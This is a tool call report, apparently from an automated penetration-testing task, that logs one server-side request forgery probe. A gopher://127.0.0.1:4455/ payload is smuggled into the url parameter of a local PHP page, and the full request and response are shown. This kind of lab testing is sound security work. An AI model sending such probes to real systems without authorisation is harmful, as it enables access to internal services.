# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: ssrf_sku_url_gopher_probe
- **Call ID**: 3EeSi6Mq0ShaXlCQNrc8OF9iGVK

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: url=gopher://127.0.0.1:4455/
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_url.php)
[info] request packet (219 bytes):
GET /sku_url.php?url=gopher%3A%2F%2F127.0.0.1%3A4455%2F HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 279ns, connect: 204.018µs, server: 18.139626ms, total: 18.679505ms
[info] response: HTTP/1.1 200 OK (body size: 453)
[info] request packet [size:219] saved to /home/djx/yakit-projects/temp/http-request-1310460582.txt
[info] response packet [size:651] saved to /home/djx/yakit-projects/temp/http-response-487867775.txt
[info] response packet (651 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 01:47:46 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 453

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
    

</body>
</html>

``````````

## STDERR

(empty)
